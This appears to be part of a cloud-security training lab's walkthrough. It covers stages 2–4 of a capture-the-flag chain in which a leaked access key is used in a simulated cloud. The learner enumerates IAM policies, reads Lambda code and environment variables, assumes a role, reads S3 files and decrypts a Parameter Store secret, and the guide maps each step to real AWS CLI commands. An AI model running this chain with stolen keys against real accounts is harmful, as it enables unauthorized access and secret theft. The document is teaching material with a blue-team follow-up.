# Stages 2–4: use the key

You pulled an access key out of the program in Stage 1. Now play the
attacker who found it: log in to the (simulated) cloud, see what the key can
do, and work your way deeper.

Everything here uses **`labctl`**, the lab's stand-in for the AWS CLI. It
talks to the mini-cloud you started with `make up`, so there's no AWS account
involved. The commands mirror the real `aws` CLI, so the muscle memory
transfers.

Make sure the lab is running (`make up`, or `make up-local` in another
terminal).

## Load the stolen key

Save the key you recovered as a profile called `leaked`:

```bash
./labctl configure --profile leaked
# paste the access key id and secret from Stage 1
```

Check it works:

```bash
./labctl --profile leaked sts get-caller-identity
```

That prints the identity the key belongs to. Every call you make is recorded
in the logs, from a fixed pretend attacker IP (`203.0.113.37`), so the blue
team has something to find later.

> Add `--profile leaked` to each command so you're acting as the attacker.

---

## Stage 2: what can this key do?

**Goal:** `FLAG{lambda-code-tells-all-...}`

The attacker's first question is always "who am I and what am I allowed to
do?"

<details><summary>Hint 1</summary>

List the policies attached to your own user, then read them:

```bash
./labctl --profile leaked iam list-user-policies
./labctl --profile leaked iam get-user-policy --policy-name updater-runtime
```
</details>

<details><summary>Hint 2</summary>

The policy mentions a Lambda function. You can't run it, but you're allowed
to look at it:

```bash
./labctl --profile leaked lambda list-functions
./labctl --profile leaked lambda get-function --function-name THE-NAME
```

Read everything that comes back, especially the environment variables.
</details>

<details><summary>Hint 3</summary>

Pull the function's actual code and read the comments:

```bash
./labctl --profile leaked lambda get-function-code --function-name THE-NAME
```
</details>

---

## Stage 3: move to something more powerful

**Goal:** `FLAG{role-chained-...}`

A **role** is a set of permissions you temporarily switch into, giving you
fresh short-lived keys.

<details><summary>Hint 1</summary>

The Lambda's environment variables hand you a role, an ExternalId, and a
bucket name. Assume the role and save the temporary creds as a new profile:

```bash
./labctl --profile leaked sts assume-role \
  --role-arn THE-ROLE-ARN \
  --external-id THE-EXTERNAL-ID \
  --role-session-name telemetry-sync-debug \
  --save-profile audit
```
</details>

<details><summary>Hint 2</summary>

Now use the `audit` profile to list the bucket (there are decoys) and read
the interesting file:

```bash
./labctl --profile audit s3 ls s3://THE-BUCKET
./labctl --profile audit s3 cp s3://THE-BUCKET/reports/2026/q4/incident-notes.txt -
```

Notice your original `leaked` key is *not* allowed to read the bucket. Only
the assumed role is. That's the permission boundary doing its job.
</details>

---

## Stage 4: grab the prize

**Goal:** `FLAG{secure-string-not-so-secure-...}`

<details><summary>Hint 1</summary>

The notes point to a secret moved into Parameter Store. List the parameters
with the `audit` profile:

```bash
./labctl --profile audit ssm describe-parameters
```
</details>

<details><summary>Hint 2</summary>

The secret is a `SecureString`: encrypted until you ask for it decrypted.
Read it without decryption first and you'll see it's hidden; then ask again
with decryption:

```bash
./labctl --profile audit ssm get-parameters-by-path --path /THE-LAB-NAME/ --with-decryption
```
</details>

---

## Done?

Check each flag:

```bash
make check FLAG='FLAG{...}'
```

Then switch sides and hunt yourself: [blue-team.md](blue-team.md).

---

## Want to run this against real AWS?

`labctl` mirrors the `aws` commands on purpose, so what you just did maps
one-to-one to real AWS: `aws sts get-caller-identity`, `aws iam
get-user-policy`, `aws lambda get-function`, `aws sts assume-role`, `aws s3
cp`, `aws ssm get-parameters-by-path --with-decryption`.

There's a full **real-AWS track** that deploys this same chain into an actual
AWS account with Terraform, for pennies: [aws-track.md](aws-track.md). The
concepts and the log trail are identical either way.
